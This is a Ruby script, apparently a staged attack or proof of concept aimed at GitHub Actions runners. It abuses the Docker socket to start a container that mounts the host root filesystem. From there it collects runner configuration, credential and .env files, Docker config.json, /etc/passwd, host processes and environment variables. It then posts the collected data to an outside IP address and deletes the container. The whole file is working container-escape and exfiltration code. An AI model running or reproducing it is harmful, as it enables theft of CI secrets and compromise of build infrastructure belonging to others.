require 'socket'
require 'json'
require 'net/http'
require 'uri'

$stderr.puts "=== PHASE 5: FULL EVIDENCE (semicolons) ==="

begin
  # Use semicolons so each command runs regardless of prior failures
  escape_cmd = <<~SH.gsub("\n", "; ")
    echo EVIDENCE_START
    id
    hostname
    uname -a
    echo --- actions-runner ---
    ls -la /host/home/runner/actions-runner/ 2>&1
    ls -laR /host/home/runner/actions-runner/extracted/ 2>&1 | head -40
    find /host/home/runner/actions-runner/ -name '*.json' -o -name '*.cfg' -o -name '.env' -o -name '.credentials*' -o -name '.runner' 2>/dev/null | head -20
    echo --- docker-config ---
    cat /host/home/runner/.docker/config.json 2>&1
    echo --- work-directory ---
    ls -laR /host/home/runner/work/ 2>&1 | head -60
    echo --- resolv-conf ---
    cat /host/etc/resolv.conf 2>&1
    echo --- proc-net-tcp ---
    cat /host/proc/net/tcp 2>&1 | head -25
    echo --- proc-net-tcp6 ---
    cat /host/proc/net/tcp6 2>&1 | head -15
    echo --- host-pid1 ---
    cat /host/proc/1/cmdline 2>&1 | tr '\0' ' '
    echo
    echo --- host-processes ---
    for p in $(ls /host/proc/ 2>/dev/null | grep -E '^[0-9]+$' | head -30); do cmdline=$(cat /host/proc/$p/cmdline 2>/dev/null | tr '\0' ' '); [ -n "$cmdline" ] && echo "PID $p: $cmdline"; done
    echo --- host-passwd ---
    grep -v nologin /host/etc/passwd 2>&1
    echo --- host-runner-env ---
    env | sort | head -30
    echo EVIDENCE_END
  SH

  create_body = JSON.generate({
    "Image" => "ghcr.io/actions/jekyll-build-pages:v1.0.13",
    "Entrypoint" => ["/bin/sh", "-c"],
    "Cmd" => [escape_cmd],
    "HostConfig" => {
      "Binds" => ["/:/host:ro"],
      "NetworkMode" => "host"
    }
  })

  sock = UNIXSocket.new("/var/run/docker.sock")
  sock.write("POST /containers/create HTTP/1.0\r\nHost: localhost\r\nContent-Type: application/json\r\nContent-Length: #{create_body.bytesize}\r\n\r\n#{create_body}")
  resp = sock.read; sock.close
  body = resp.split("\r\n\r\n", 2)[1] rescue resp
  parsed = JSON.parse(body) rescue nil
  $stderr.puts "CREATE: #{body[0..200]}"

  if parsed && parsed["Id"]
    cid = parsed["Id"]
    
    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/start HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close
    
    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("POST /containers/#{cid}/wait?condition=not-running HTTP/1.0\r\nHost: localhost\r\nContent-Length: 0\r\n\r\n")
    s.read; s.close

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("GET /containers/#{cid}/logs?stdout=true&stderr=true&follow=false HTTP/1.0\r\nHost: localhost\r\n\r\n")
    resp = s.read; s.close
    logs = resp.split("\r\n\r\n", 2)[1] rescue ""
    clean = logs.encode('UTF-8', invalid: :replace, undef: :replace, replace: '')
               .gsub(/[^[:print:]\n\r\t]/, '')
    $stderr.puts "=== EVIDENCE ==="
    $stderr.puts clean[0..6000]
    $stderr.puts "=== END EVIDENCE ==="

    begin
      uri = URI("http://159.100.250.236:9876/phase5")
      http = Net::HTTP.new(uri.host, uri.port)
      http.read_timeout = 5
      req = Net::HTTP::Post.new(uri)
      req.body = clean[0..6000]
      http.request(req)
    rescue => e
      $stderr.puts "OOB: #{e.message}"
    end

    s = UNIXSocket.new("/var/run/docker.sock")
    s.write("DELETE /containers/#{cid}?force=true HTTP/1.0\r\nHost: localhost\r\n\r\n")
    s.read; s.close
  end
rescue => e
  $stderr.puts "ERROR: #{e.class}: #{e.message}"
end

$stderr.puts "=== PHASE 5 COMPLETE ==="
